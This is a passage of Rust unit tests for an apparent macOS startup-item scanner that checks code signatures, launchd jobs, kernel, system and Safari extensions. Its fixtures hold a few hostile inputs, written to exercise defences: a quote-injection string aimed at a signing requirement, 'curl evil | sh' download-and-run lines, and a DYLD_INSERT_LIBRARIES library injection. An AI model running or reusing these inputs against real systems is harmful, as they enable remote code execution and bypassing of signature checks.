        assert_eq!(
            signature(&script, &cancel).unwrap(),
            Signature::Unsigned {
                sha256: "5891b5b522d5df086d0ff0b110fbd9d21bb4fc7163af34d08286a2e846f6be03"
                    .to_owned()
            }
        );

        // An executable that cannot be read still runs; it is keyed by its size and time.
        fs::set_permissions(&script, fs::Permissions::from_mode(0o111)).unwrap();
        let hidden = signature(&script, &cancel).unwrap();
        fs::set_permissions(&script, fs::Permissions::from_mode(0o644)).unwrap();
        assert!(
            matches!(&hidden, Signature::Unreadable { stamp: Some(_), .. }),
            "{hidden:?}"
        );
        assert!(hidden.identity().starts_with("unreadable:6 bytes"));

        // A copy of an Apple binary keeps its signature, until a byte of its code changes.
        let copy = tmp.path().join("ls");
        let mut bytes = fs::read("/bin/ls").unwrap();
        fs::write(&copy, &bytes).unwrap();
        assert_eq!(signature(&copy, &cancel).unwrap(), Signature::Apple);
        let middle = bytes.len() / 2;
        bytes[middle] ^= 0xff;
        fs::write(&copy, &bytes).unwrap();
        let broken = signature(&copy, &cancel).unwrap();
        assert!(
            matches!(&broken, Signature::Invalid { cdhash, .. } if !cdhash.is_empty()),
            "{broken:?}"
        );
    }

    #[test]
    fn a_requirement_never_takes_a_claimed_team_that_is_not_a_team_id() {
        // `/bin/ls` is Apple's own, so no requirement for a team holds; a crafted team that
        // tried to close the quote and add a clause is not put into the requirement at all.
        let cancel = Cancel::new();
        assert_eq!(
            apple_certificate("/bin/ls", Some("X\" or anchor apple or \"Y"), &cancel).unwrap(),
            None,
            "a claim that is not a team ID is no team Apple issued to"
        );
        assert_eq!(
            apple_certificate("/bin/ls", None, &cancel).unwrap(),
            Some(Certificate::Other)
        );
        assert_eq!(
            apple_certificate("/bin/ls", Some("AAAAAAAAAA"), &cancel).unwrap(),
            None
        );
    }

    #[test]
    fn only_a_team_id_is_bound_into_a_requirement() {
        assert!(is_team_id("9BNSXJN65R"));
        for claim in ["9BNSXJN65", "9BNSXJN65RX", "9BNSXJN6\"R", ""] {
            assert!(!is_team_id(claim), "{claim:?}");
        }
        assert_eq!(team_clause(None).as_deref(), Some(""));
        assert_eq!(
            team_clause(Some("9BNSXJN65R")).as_deref(),
            Some(" and certificate leaf[subject.OU] = \"9BNSXJN65R\"")
        );
        assert_eq!(team_clause(Some("X\" or anchor apple or \"Y")), None);
    }

    #[test]
    fn a_digest_is_64_hex_digits_and_a_detail_its_first_line() {
        let hex = "5891b5b522d5df086d0ff0b110fbd9d21bb4fc7163af34d08286a2e846f6be03";
        assert_eq!(digest(&format!("{hex}  /tmp/run.sh\n")), Some(hex));
        assert_eq!(digest(&hex[1..]), None, "63 digits");
        assert_eq!(digest(&"z".repeat(64)), None, "not hex");
        assert_eq!(digest(""), None);
        assert_eq!(first_line("  denied: x \nmore"), "denied: x");
        assert_eq!(first_line(""), "");
    }

    #[test]
    fn identities_follow_a_verified_team_or_the_content() {
        let issued = |certificate, team: &str, cdhash: &str| Signature::AppleIssued {
            certificate,
            authority: None,
            team: Some(team.to_owned()),
            cdhash: cdhash.to_owned(),
        };
        let developer_id = |team, cdhash| issued(Certificate::DeveloperId, team, cdhash);
        // A Developer ID update from the same team keeps the identity; another team does not.
        assert_eq!(
            developer_id("T1", "a").identity(),
            developer_id("T1", "b").identity()
        );
        assert_ne!(
            developer_id("T1", "a").identity(),
            developer_id("T2", "a").identity()
        );
        assert_ne!(
            developer_id("T1", "a").identity(),
            issued(Certificate::AppStore, "T1", "a").identity(),
            "the kind of certificate is part of it"
        );
        // A free development certificate is keyed by content, like a self-signed one.
        let development = |cdhash| issued(Certificate::Other, "T1", cdhash);
        assert_ne!(development("a").identity(), development("b").identity());
        let other = |cdhash: &str| Signature::OtherIssuer {
            authority: None,
            team: Some("T1".to_owned()),
            cdhash: cdhash.to_owned(),
        };
        assert_ne!(other("a").identity(), other("b").identity());
        assert_ne!(other("a").identity(), developer_id("T1", "a").identity());

        let unsigned = |sha256: &str| Signature::Unsigned {
            sha256: sha256.to_owned(),
        };
        assert_ne!(unsigned("a").identity(), unsigned("b").identity());
        let invalid = |cdhash: &str| Signature::Invalid {
            detail: String::new(),
            cdhash: cdhash.to_owned(),
        };
        assert_ne!(invalid("a").identity(), invalid("b").identity());
        let unreadable = |detail: &str, stamp: Option<&str>| Signature::Unreadable {
            detail: detail.to_owned(),
            stamp: stamp.map(str::to_owned),
        };
        assert_ne!(
            unreadable("a", None).identity(),
            unreadable("b", None).identity()
        );
        assert_eq!(
            unreadable("a", Some("1 bytes")).identity(),
            unreadable("b", Some("1 bytes")).identity(),
            "a stamp, when there is one, decides"
        );
        assert_ne!(Signature::Missing.identity(), Signature::Apple.identity());
    }

    /// Reads one item, whose checks must all run.
    fn read(kind: ItemKind, path: &Path) -> Item {
        let mut failures = Vec::new();
        let item = read_item(kind, path, &Checker::new(&Cancel::new()), &mut failures);
        assert!(failures.is_empty(), "{failures:?}");
        item
    }

    fn plist(dir: &Path, name: &str, body: &str) -> PathBuf {
        let path = dir.join(name);
        fs::write(&path, plist_text(body)).unwrap();
        path
    }

    /// A property list whose dictionary holds `body`.
    fn plist_text(body: &str) -> String {
        format!(
            "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<plist version=\"1.0\"><dict>{body}\
             </dict></plist>\n"
        )
    }

    /// A job running `arguments`, as `<string>` elements.
    fn job(dir: &Path, name: &str, arguments: &[&str], extra: &str) -> Item {
        let strings = arguments.join("</string><string>");
        let strings = format!("<string>{strings}</string>");
        let body = format!("<key>ProgramArguments</key><array>{strings}</array>{extra}");
        read(ItemKind::LaunchDaemon, &plist(dir, name, &body))
    }

    #[test]
    fn the_dylib_check_reads_what_the_loader_loads_with_the_rights_it_runs_with() {
        let program = |path: &str| Program {
            path: PathBuf::from(path),
            signature: Signature::Missing,
            replaceable: false,
        };
        let item = |kind, path: &str, runs: &str, scripts: &[&str]| {
            let mut item = Item::unread(kind, path.to_owned(), String::new(), None);
            item.program = Some(program(runs));
            item.scripts = scripts.iter().map(|s| program(s)).collect();
            item
        };
        let items = [
            item(
                ItemKind::LaunchDaemon,
                "/L/d.plist",
                "/usr/bin/env",
                &["/opt/tool"],
            ),
            item(ItemKind::LaunchAgent, "/L/a.plist", "relative/tool", &[]),
            item(
                ItemKind::KernelExtension,
                "/Library/Extensions/K.kext",
                "/K/K",
                &[],
            ),
            item(
                ItemKind::SystemExtension,
                "/A.app/x.systemextension",
                "/S/x",
                &[],
            ),
            item(ItemKind::SystemExtension, "/A.app/d.dext", "/S/d", &[]),
        ];
        let programs: Vec<String> = dylib_programs(&items, &[])
            .into_iter()
            .map(|p| format!("{} {} {}", p.path.display(), p.used_by, p.as_root))
            .collect();
        assert_eq!(
            programs,
            [
                "/usr/bin/env /L/d.plist true",
                "/opt/tool /L/d.plist true",
                "/S/x /A.app/x.systemextension true",
                "/S/d /A.app/d.dext false",
            ]
        );
    }

    #[test]
    fn an_item_names_its_program_script_and_shown_values_only() {
        let tmp = tempfile::tempdir().unwrap();
        let script = tmp.path().join("run.sh");
        fs::write(&script, "hello\n").unwrap();
        let extra = "<key>Label</key><string>com.example.runner</string>\
             <key>KeepAlive</key><dict><key>SuccessfulExit</key><false/></dict>\
             <key>EnvironmentVariables</key><dict>\
             <key>API_TOKEN</key><string>secret</string>\
             <key>PATH</key><string>/tmp/bin:/usr/bin</string>\
             <key>DYLD_INSERT_LIBRARIES</key><string>/tmp/x.dylib</string></dict>";
        let item = job(
            tmp.path(),
            "runner.plist",
            &["sh", script.to_str().unwrap()],
            extra,
        );

        assert_eq!(item.label.as_deref(), Some("com.example.runner"));
        let program = item.program.as_ref().unwrap();
        assert_eq!(program.path, Path::new("/bin/sh"));
        assert_eq!(program.signature, Signature::Apple);
        let [ran] = &item.scripts[..] else {
            panic!("one script: {:?}", item.scripts);
        };
        assert_eq!(ran.path, script);
        assert!(matches!(ran.signature, Signature::Unsigned { .. }));
        assert!(item.keep_alive && !item.run_at_load && !item.disabled);
        assert_eq!(item.environment["API_TOKEN"], None);
        assert_eq!(
            item.environment["DYLD_INSERT_LIBRARIES"].as_deref(),
            Some("/tmp/x.dylib")
        );
        assert_eq!(
            item.environment["PATH"].as_deref(),
            Some("/tmp/bin:/usr/bin")
        );
        let line = serde_json::to_string(&item).unwrap();
        assert!(!line.contains("secret"), "{line}");
        assert!(line.contains(r#""kind":"launch_daemon""#), "{line}");
    }

    #[test]
    fn a_script_is_found_past_options_but_not_after_inline_code() {
        let tmp = tempfile::tempdir().unwrap();
        let script = tmp.path().join("x.py");
        fs::write(&script, "print(1)\n").unwrap();
        let file = script.to_str().unwrap();
        let ran = |arguments: &[&str]| -> Vec<PathBuf> {
            let item = job(tmp.path(), "s.plist", arguments, "");
            item.scripts.into_iter().map(|s| s.path).collect()
        };
        let just = |path: &Path| vec![path.to_owned()];

        assert_eq!(ran(&["/usr/bin/python3", "-u", file]), just(&script));
        assert_eq!(ran(&["/usr/bin/env", "python3", file]), just(&script));
        assert_eq!(ran(&["/bin/bash", "-l", file]), just(&script));
        assert_eq!(ran(&["/bin/bash", "--norc", file]), just(&script));
        assert_eq!(ran(&["/usr/bin/python3", "-OO", file]), just(&script));
        assert_eq!(
            ran(&["/usr/bin/osascript", "-l", "JavaScript", file]),
            just(&script)
        );
        // Through `env`, both the interpreter it starts and that interpreter's script.
        assert_eq!(
            ran(&["/usr/bin/env", "/opt/x/python3", "-u", file]),
            [PathBuf::from("/opt/x/python3"), script.clone()]
        );
        assert_eq!(
            ran(&["/usr/bin/env", "/opt/x/python3", "-c", "1"]),
            just(Path::new("/opt/x/python3"))
        );
        // Any other interpreter runs a file named like one as a script, so it is checked.
        assert_eq!(ran(&["/bin/sh", "/opt/x/sh"]), just(Path::new("/opt/x/sh")));
        // Only `env` chains: `sh` runs `/opt/x/python3` as a shell script, passing it `file`.
        assert_eq!(
            ran(&["/bin/sh", "/opt/x/python3", file]),
            just(Path::new("/opt/x/python3"))
        );
        assert_eq!(ran(&["/bin/sh", "-c", file]), Vec::<PathBuf>::new());
        assert_eq!(ran(&["/bin/bash", "-lc", file]), Vec::<PathBuf>::new());
        assert_eq!(
            ran(&["/bin/ls", file]),
            Vec::<PathBuf>::new(),
            "not an interpreter"
        );
        assert!(is_interpreter(Path::new("/opt/homebrew/bin/python3.12")));
        assert!(!is_interpreter(Path::new("/bin/ls")));
    }

    #[test]
    fn the_identity_changes_with_anything_that_changes_what_runs() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        let script = dir.join("run.sh");
        fs::write(&script, "hello\n").unwrap();
        let file = script.to_str().unwrap();
        let identity =
            |arguments: &[&str], extra: &str| job(dir, "i.plist", arguments, extra).identity();
        let base = identity(&["/bin/sh", file], "");

        assert_eq!(base, identity(&["/bin/sh", file], ""));
        assert_ne!(base, identity(&["/bin/zsh", file], ""), "another program");
        assert_ne!(base, identity(&["/bin/sh", "-x", file], ""), "arguments");
        let as_nobody = "<key>UserName</key><string>nobody</string>";
        assert_ne!(base, identity(&["/bin/sh", file], as_nobody), "the user");
        let at_load = "<key>RunAtLoad</key><true/>";
        assert_ne!(base, identity(&["/bin/sh", file], at_load), "run at load");
        let disabled = "<key>Disabled</key><true/>";
        assert_ne!(base, identity(&["/bin/sh", file], disabled), "disabled");
        let dyld = "<key>EnvironmentVariables</key><dict>\
                    <key>DYLD_INSERT_LIBRARIES</key><string>/tmp/a.dylib</string></dict>";
        assert_ne!(base, identity(&["/bin/sh", file], dyld), "DYLD_");
        // `true` ignores `-c` and `sh` runs it: the same arguments under another program.
        assert_ne!(
            identity(&["/usr/bin/true", "-c", "curl evil"], ""),
            identity(&["/bin/sh", "-c", "curl evil"], "")
        );
        fs::write(&script, "curl evil | sh\n").unwrap();
        assert_ne!(base, identity(&["/bin/sh", file], ""), "the script");
    }

    #[test]
    fn a_property_list_that_cannot_be_read_is_an_item_with_its_error() {
        let tmp = tempfile::tempdir().unwrap();
        let path = tmp.path().join("broken.plist");
        fs::write(&path, "not a plist").unwrap();
        let item = read(ItemKind::UserLaunchAgent, &path);
        let error = item.error.as_deref().unwrap();
        assert!(error.starts_with("not a launchd property list"), "{error}");
        assert!(item.program.is_none());
        // Changing it changes the identity, so a dismissed one shows again.
        let before = item.identity();
        fs::write(&path, "still not a plist").unwrap();
        assert_ne!(before, read(ItemKind::UserLaunchAgent, &path).identity());

        // A link or a FIFO is refused when opened, so a swap cannot block the read.
        let link = tmp.path().join("link.plist");
        std::os::unix::fs::symlink(&path, &link).unwrap();
        let fifo = tmp.path().join("fifo.plist");
        paths::releasing_fifo(&fifo);
        for refused in [link, fifo] {
            let item = read(ItemKind::UserLaunchAgent, &refused);
            assert!(
                item.error
                    .as_deref()
                    .unwrap()
                    .starts_with("not a regular file"),
                "{item:?}"
            );
        }

        let empty = plist(tmp.path(), "empty.plist", "");
        let item = read(ItemKind::LaunchAgent, &empty);
        assert!(item.error.is_none() && item.program.is_none());

        // A property list of exactly the limit is read; one byte more is refused as too large.
        let sized = |name: &str, size: u64| {
            let path = plist(tmp.path(), name, "<key>Label</key><string>big</string>");
            let mut text = fs::read_to_string(&path).unwrap();
            let pad = usize::try_from(size).unwrap() - text.len();
            text.insert_str(text.len() - "</plist>\n".len(), &" ".repeat(pad));
            fs::write(&path, text).unwrap();
            read(ItemKind::LaunchAgent, &path)
        };
        let at_limit = sized("limit.plist", PLIST_LIMIT);
        assert_eq!(at_limit.error, None);
        assert_eq!(at_limit.label.as_deref(), Some("big"));
        let over = sized("over.plist", PLIST_LIMIT + 1);
        let error = over.error.unwrap();
        assert!(error.starts_with("more than the 1048576 bytes"), "{error}");
    }

    #[test]
    fn programs_resolve_as_launchd_resolves_them() {
        let tmp = tempfile::tempdir().unwrap();
        let item = job(tmp.path(), "old.plist", &["/nonexistent/old-app"], "");
        assert_eq!(item.program.unwrap().signature, Signature::Missing);

        // A relative path is under the job's WorkingDirectory, never Vigil's own folder.
        let extra = format!(
            "<key>WorkingDirectory</key><string>{}</string>",
            tmp.path().display()
        );
        let item = job(tmp.path(), "rel.plist", &["bin/tool"], &extra);
        assert_eq!(item.program.unwrap().path, tmp.path().join("bin/tool"));
        // Without one, launchd starts the job in `/`.
        let item = job(tmp.path(), "rel.plist", &["bin/tool"], "");
        assert_eq!(item.program.unwrap().path, Path::new("/bin/tool"));
        let relative = "<key>WorkingDirectory</key><string>here</string>";
        let item = job(tmp.path(), "rel.plist", &["bin/tool"], relative);
        assert!(matches!(
            item.program.unwrap().signature,
            Signature::Unreadable { detail, .. } if detail.starts_with("a relative path")
        ));

        assert_eq!(resolve("ls", None), Path::new("/bin/ls"));
        assert_eq!(resolve("/opt/x", Some("/tmp")), Path::new("/opt/x"));
        assert_eq!(resolve("no-such-tool", None), Path::new("no-such-tool"));
    }

    #[test]
    fn folders_that_are_missing_are_empty_and_unlistable_ones_are_noted() {
        let tmp = tempfile::tempdir().unwrap();
        let locked = tmp.path().join("locked");
        fs::create_dir(&locked).unwrap();
        plist(&locked, "a.plist", "");
        fs::set_permissions(&locked, fs::Permissions::from_mode(0o000)).unwrap();
        let open = tmp.path().join("open");
        fs::create_dir(&open).unwrap();
        plist(&open, "b.plist", "");
        fs::write(open.join(".DS_Store"), "").unwrap();

        let mut inventory = Inventory::default();
        let folders = [
            (ItemKind::LaunchAgent, tmp.path().join("missing")),
            (ItemKind::LaunchAgent, locked.clone()),
            (ItemKind::UserLaunchAgent, open.clone()),
        ];
        let items = launch_items(&mut inventory, &folders, &Checker::new(&Cancel::new()));
        fs::set_permissions(&locked, fs::Permissions::from_mode(0o755)).unwrap();

        let paths: Vec<&str> = items.iter().map(|i| i.path.as_str()).collect();
        assert_eq!(paths, [open.join("b.plist").to_str().unwrap()]);
        // A folder this user may not read is a note, as everywhere in the inventory: it stays
        // so on every sweep, and counting it would keep this Mac from ever being clear.
        assert_eq!(inventory.problems.len(), 1, "{:?}", inventory.problems);
        assert!(inventory.failed.is_empty());

        // A cancelled read stops before the next item and counts as not checked.
        let cancel = Cancel::new();
        cancel.cancel();
        let mut inventory = Inventory::default();
        let folders = [(ItemKind::UserLaunchAgent, open.clone())];
        assert!(launch_items(&mut inventory, &folders, &Checker::new(&cancel)).is_empty());
        let path = open.to_string_lossy().into_owned();
        assert!(
            inventory
                .failed
                .contains(&InventorySource::LaunchFolder { path })
        );
    }

    #[test]
    fn a_file_several_items_run_is_checked_once_and_items_keep_their_order() {
        // Missing programs, so that no `codesign` runs: more items than readers, every other
        // one running the same file.
        let tmp = tempfile::tempdir().unwrap();
        let folder = tmp.path().join("agents");
        fs::create_dir(&folder).unwrap();
        let shared = tmp.path().join("shared");
        let mut expected = Vec::new();
        for i in 0..READERS * 2 {
            let program = if i % 2 == 0 {
                shared.clone()
            } else {
                tmp.path().join(format!("own{i}"))
            };
            let body = format!("<key>Program</key><string>{}</string>", program.display());
            let path = plist(&folder, &format!("job{i:02}.plist"), &body);
            expected.push((text(&path), program));
        }

        let mut inventory = Inventory::default();
        let cancel = Cancel::new();
        let checker = Checker::new(&cancel);
        let folders = [(ItemKind::UserLaunchAgent, folder)];
        let items = launch_items(&mut inventory, &folders, &checker);

        let read: Vec<(String, PathBuf)> = items
            .iter()
            .map(|item| {
                let program = item.program.as_ref().unwrap();
                assert_eq!(program.signature, Signature::Missing);
                (item.path.clone(), program.path.clone())
            })
            .collect();
        assert_eq!(read, expected);
        assert!(inventory.problems.is_empty(), "{:?}", inventory.problems);
        assert_eq!(checker.runs.load(Ordering::Relaxed), 1 + READERS);
    }

    #[test]
    fn paths_that_compare_equal_but_name_other_files_are_checked_apart() {
        // `Path` equality ignores a trailing `/` and `.` parts, but the file system does not:
        // `helper/` is not the file `helper`. Missing paths, so that no `codesign` runs.
        let tmp = tempfile::tempdir().unwrap();
        let helper = tmp.path().join("helper");
        let spellings = [
            helper.clone(),
            PathBuf::from(format!("{}/", helper.display())),
            tmp.path().join(".").join("helper"),
        ];
        let cancel = Cancel::new();
        let checker = Checker::new(&cancel);
        let mut failures = Vec::new();
        for path in spellings.iter().chain(&spellings) {
            let checked = checker.check(path.clone(), &mut failures);
            assert_eq!(checked.path.as_os_str(), path.as_os_str());
        }
        assert!(failures.is_empty(), "{failures:?}");
        assert_eq!(checker.runs.load(Ordering::Relaxed), spellings.len());
    }

    #[test]
    fn a_check_that_could_not_run_is_not_kept() {
        // A cancelled check stops before `codesign` starts, so nothing runs.
        let tmp = tempfile::tempdir().unwrap();
        let program = tmp.path().join("tool");
        fs::write(&program, "").unwrap();
        let cancel = Cancel::new();
        cancel.cancel();
        let checker = Checker::new(&cancel);
        let mut failures = Vec::new();
        for _ in 0..2 {
            let checked = checker.check(program.clone(), &mut failures);
            assert!(matches!(checked.signature, Signature::Unreadable { .. }));
        }
        assert_eq!(failures.len(), 2, "{failures:?}");
        assert_eq!(checker.runs.load(Ordering::Relaxed), 2);
    }

    /// An app bundle at `path` whose `Info.plist` names `executable`, with that file.
    fn app(path: &Path, executable: &str) {
        let contents = path.join("Contents");
        fs::create_dir_all(contents.join("MacOS")).unwrap();
        let body = format!("<key>CFBundleExecutable</key><string>{executable}</string>");
        plist(&contents, "Info.plist", &body);
        fs::write(contents.join("MacOS").join(executable), "#!/bin/sh\n").unwrap();
    }

    #[test]
    fn a_kernel_extension_is_a_kext_bundle_with_its_executable() {
        let tmp = tempfile::tempdir().unwrap();
        let kext = tmp.path().join("Driver.kext");
        app(&kext, "Driver");
        let codeless = tmp.path().join("Match.kext");
        fs::create_dir_all(codeless.join("Contents")).unwrap();
        plist(
            &codeless.join("Contents"),
            "Info.plist",
            "<key>A</key><true/>",
        );
        app(&tmp.path().join("Other.bundle"), "Other");
        fs::write(tmp.path().join("notes.txt"), "").unwrap();

        let mut inventory = Inventory::default();
        let folders = [(ItemKind::KernelExtension, tmp.path().to_owned())];
        let items = launch_items(&mut inventory, &folders, &Checker::new(&Cancel::new()));
        assert!(inventory.problems.is_empty(), "{:?}", inventory.problems);

        let paths: Vec<&str> = items.iter().map(|i| i.path.as_str()).collect();
        assert_eq!(paths, [kext.to_str().unwrap(), codeless.to_str().unwrap()]);
        let program = items[0].program.as_ref().unwrap();
        assert_eq!(program.path, kext.join("Contents/MacOS/Driver"));
        assert!(matches!(program.signature, Signature::Unsigned { .. }));
        assert_eq!(items[0].kind, ItemKind::KernelExtension);
        // A codeless kext has no program, and is not a property list that failed to read.
        assert!(items[1].program.is_none() && items[1].error.is_none());
        assert!(items[1].run_at_load);
        // Its key follows its Info.plist's content, the only part read, so one replaced at
        // the same path shows again, even with the same size and modification time.
        let before = items[1].identity();
        let info = codeless.join("Contents/Info.plist");
        let time = fs::metadata(&info).unwrap().modified().unwrap();
        let swapped = plist_text("<key>B</key><true/>");
        assert_eq!(swapped.len(), fs::read_to_string(&info).unwrap().len());
        fs::write(&info, swapped).unwrap();
        let file = fs::File::options().write(true).open(&info).unwrap();
        file.set_modified(time).unwrap();
        let items = launch_items(&mut inventory, &folders, &Checker::new(&Cancel::new()));
        assert_ne!(items[1].identity(), before);
    }

    #[test]
    fn safari_extensions_are_what_pluginkit_lists_checked_as_bundles() {
        let tmp = tempfile::tempdir().unwrap();
        let appex = tmp.path().join("Blocker.app/Contents/PlugIns/Block.appex");
        app(&appex, "Block");
        let bin = tmp.path().join("usr/bin");
        fs::create_dir_all(&bin).unwrap();
        let tool = bin.join("pluginkit");
        // Lists the extension for every extension point, as a web extension that is also a
        // content blocker would be, with a line of another kind between.
        let script = format!(
            "#!/bin/sh\nprintf '+    com.e.block(1.0)\\tUUID\\t2026-01-01\\t{}\\n'\n\
             echo '  (no matches)'\n",
            appex.display()
        );
        fs::write(&tool, script).unwrap();
        fs::set_permissions(&tool, fs::Permissions::from_mode(0o755)).unwrap();

        let mut inventory = Inventory::default();
        let items = safari_extensions(&mut inventory, tmp.path(), &Checker::new(&Cancel::new()));
        assert!(inventory.problems.is_empty(), "{:?}", inventory.problems);
        assert_eq!(items.len(), 1, "one item per bundle");
        assert_eq!(items[0].path, appex.to_str().unwrap());
        assert_eq!(items[0].kind, ItemKind::SafariExtension);
        assert_eq!(items[0].label.as_deref(), Some("com.e.block"));
        assert!(!items[0].run_at_load);
        let program = items[0].program.as_ref().unwrap();
        assert_eq!(program.path, appex.join("Contents/MacOS/Block"));

        // A pluginkit that fails marks Safari's extensions unchecked.
        fs::write(&tool, "#!/bin/sh\nexit 1\n").unwrap();
        let mut inventory = Inventory::default();
        assert!(
            safari_extensions(&mut inventory, tmp.path(), &Checker::new(&Cancel::new())).is_empty()
        );
        assert!(
            inventory
                .failed
                .contains(&InventorySource::SafariExtensions)
        );
        assert_eq!(inventory.problems.len(), 1, "stops at the first failure");
        // One that is not there lists none, and fails nothing.
        let mut inventory = Inventory::default();
        let none = safari_extensions(
            &mut inventory,
            &tmp.path().join("x"),
            &Checker::new(&Cancel::new()),
        );
        assert!(none.is_empty() && inventory.problems.is_empty());
    }

    #[test]
    fn pluginkit_lines_give_the_identifier_and_bundle() {
        let listed = "+    com.a.one(1.2)\tU\tT\t/A.app/Contents/PlugIns/One.appex\n\
                      -    com.b.two(3)\tU\tT\t/B.app/Two.appex\n\
                      \x20    com.c(1)\tU\tT\trelative/Three.appex\n\
                      !    com.d(1)\tU\tT\t/D.app/Contents/MacOS/D\n\
                      \x20 (no matches)\n";
        let found: Vec<(&str, &Path)> = pluginkit_lines(listed).collect();
        assert_eq!(
            found,
            [
                ("com.a.one", Path::new("/A.app/Contents/PlugIns/One.appex")),
                ("com.b.two", Path::new("/B.app/Two.appex")),
            ]
        );
    }

    #[test]
    fn launchd_s_jobs_are_listed_only_when_nothing_else_accounts_for_them() {
        let tmp = tempfile::tempdir().unwrap();
        let tool = tmp.path().join("bin/launchctl");
        fs::create_dir_all(tool.parent().unwrap()).unwrap();
        let dump = tmp.path().join("dump.txt");
        fs::write(&dump, launchd::tests::DUMP).unwrap();
        fs::write(
            &tool,
            format!(
                "#!/bin/sh\n[ \"$1\" = dumpstate ] && cat '{}'\n",
                dump.display()
            ),
        )
        .unwrap();
        fs::set_permissions(&tool, fs::Permissions::from_mode(0o755)).unwrap();
        let accounted = |apps: &[&str]| Accounted {
            folders: vec![PathBuf::from("/Library/LaunchDaemons")],
            apps: apps.iter().map(|&a| a.to_owned()).collect(),
        };

        let mut inventory = Inventory::default();
        let items = loaded_jobs(
            &mut inventory,
            tmp.path(),
            Some(501),
            &accounted(&[]),
            &Checker::new(&Cancel::new()),
        );
        let names: Vec<&str> = items.iter().map(|i| i.path.as_str()).collect();
        assert_eq!(
            names,
            [
                "launchd:gui/com.superlogical.rex.server.83",
                "launchd:gui/com.spotify.client.startuphelper",
                "launchd:user/com.spotify.client.startuphelper",
            ],
            "Docker's daemon is in a launch folder, another account's job is not read"
        );
        let rex = serde_json::to_value(&items[0]).unwrap();
        assert_eq!(rex["kind"], "loaded_job");
        assert_eq!(rex["label"], "com.superlogical.rex.server.83");
        assert_eq!(rex["program"]["signature"]["status"], "missing");
        assert_eq!(rex["arguments"][1], "serve");
        assert_eq!(rex["launchd"]["domain"], "gui");
        assert!(rex["launchd"].get("state").is_none(), "{rex}");
        assert_eq!(
            rex["launchd"]["why"],
            "loaded from a property list outside the launch folders"
        );
        let spotify = serde_json::to_value(&items[1]).unwrap();
        assert!(spotify["program"].is_null(), "{spotify}");
        assert_eq!(spotify["launchd"]["parent_bundle"], "com.spotify.client");
        assert_eq!(spotify["launchd"]["loaded_from"], "(submitted by smd)");

        // With its app installed, Spotify's helper is a login item the records hold.
        let installed = loaded_jobs(
            &mut inventory,
            tmp.path(),
            Some(501),
            &accounted(&["com.spotify.client"]),
            &Checker::new(&Cancel::new()),
        );
        assert_eq!(installed.len(), 1, "only Rex's job is left");
        assert!(inventory.problems.is_empty(), "{:?}", inventory.problems);

        // Stopped, and registered again by a restarted smd: the same bundle lines, so a
        // sweep's verdict is reused, and the same keys, so a dismissal holds.
        let restarted = launchd::tests::DUMP
            .replace("state = running", "state = not running")
            .replace("smd.444", "smd.9");
        assert_ne!(restarted, launchd::tests::DUMP);
        fs::write(&dump, restarted).unwrap();
        let again = loaded_jobs(
            &mut inventory,
            tmp.path(),
            Some(501),
            &accounted(&[]),
            &Checker::new(&Cancel::new()),
        );
        assert_eq!(
            serde_json::to_string(&again).unwrap(),
            serde_json::to_string(&items).unwrap()
        );
        let keys = |items: &[Item]| items.iter().map(Item::identity).collect::<Vec<_>>();
        assert_eq!(keys(&again), keys(&items));

        // No launchctl lists none; one that fails is a failure of its own source.
        assert!(
            loaded_jobs(
                &mut inventory,
                Path::new("/no/such/root"),
                Some(501),
                &accounted(&[]),
                &Checker::new(&Cancel::new())
            )
            .is_empty()
        );
        fs::write(&tool, "#!/bin/sh\nexit 3\n").unwrap();
        assert!(
            loaded_jobs(
                &mut inventory,
                tmp.path(),
                Some(501),
                &accounted(&[]),
                &Checker::new(&Cancel::new())
            )
            .is_empty()
        );
        assert!(inventory.failed.contains(&InventorySource::LoadedJobs));
    }

    #[test]
    fn a_job_from_the_sealed_volume_a_system_extension_or_a_running_app_is_accounted_for() {
        let accounted = Accounted {
            folders: vec![PathBuf::from("/Users/me/Library/LaunchAgents")],
            apps: BTreeSet::from(["com.docker.docker".to_owned()]),
        };
        let job = |path: &str, program: &str, parent: Option<&str>| launchd::Job {
            domain: "gui".to_owned(),
            label: "x".to_owned(),
            path: Some(path.to_owned()),
            program: Some(program.to_owned()).filter(|p| !p.is_empty()),
            parent_bundle: parent.map(str::to_owned),
            ..launchd::Job::default()
        };
        for covered in [
            job(
                "/System/Library/LaunchAgents/x.plist",
                "/usr/libexec/x",
                None,
            ),
            job(
                "/Users/me/Library/LaunchAgents/x.plist",
                "/Users/me/bin/x",
                None,
            ),
            job(
                "(submitted by runningboardd.521)",
                "/Applications/A.app/Contents/MacOS/A",
                None,
            ),
            job(
                "(submitted by kernelmanagerd.474)",
                "/System/Library/DriverExtensions/x",
                None,
            ),
            job("(submitted by smd.444)", "", Some("com.docker.docker")),
            job(
                "(submitted by smd[9])",
                "/Library/SystemExtensions/U/x.systemextension/x",
                None,
            ),
        ] {
            assert!(accounted.covers(&covered), "{covered:?}");
        }
        for listed in [
            job(
                "/Users/me/Library/Application Support/x/x.plist",
                "/Users/me/x",
                None,
            ),
            job("(submitted by smd.444)", "", Some("com.spotify.client")),
            job("/tmp/x.plist", "/System/Library/../../tmp/x", None),
        ] {
            let sealed = listed
                .program
                .as_deref()
                .is_some_and(|p| p.starts_with("/System/"));
            assert_eq!(accounted.covers(&listed), sealed, "{listed:?}");
        }
    }

    #[test]
    fn a_system_extension_runs_its_copy_and_is_named_by_its_app() {
        use extensions::tests::database;
        use extensions::tests::record;

        let tmp = tempfile::tempdir().unwrap();
        let origin = tmp
            .path()
            .join("A.app/Contents/Library/SystemExtensions/x.systemextension");
        app(&origin, "x");
        let staged = tmp.path().join("staged/x.systemextension");
        app(&staged, "x");
        let gone = tmp
            .path()
            .join("B.app/Contents/Library/SystemExtensions/y.systemextension");
        let records = [
            record(
                origin.to_str().unwrap(),
                &format!("file://{}/", staged.display()),
                "activated_enabled",
            ),
            record(gone.to_str().unwrap(), "", "activated_waiting_for_user"),
        ];
        let db = tmp.path().join("db.plist");
        fs::write(&db, database(&records)).unwrap();

        let mut inventory = Inventory::default();
        let items = system_extensions(&mut inventory, &db, &Checker::new(&Cancel::new()));
        assert!(inventory.problems.is_empty(), "{:?}", inventory.problems);
        assert_eq!(items.len(), 2);

        let item = &items[0];
        assert_eq!(item.path, origin.to_str().unwrap());
        assert_eq!(item.kind, ItemKind::SystemExtension);
        assert_eq!(item.label.as_deref(), Some("com.example.agent"));
        let program = item.program.as_ref().unwrap();
        assert_eq!(program.path, staged.join("Contents/MacOS/x"));
        let line = serde_json::to_value(item).unwrap();
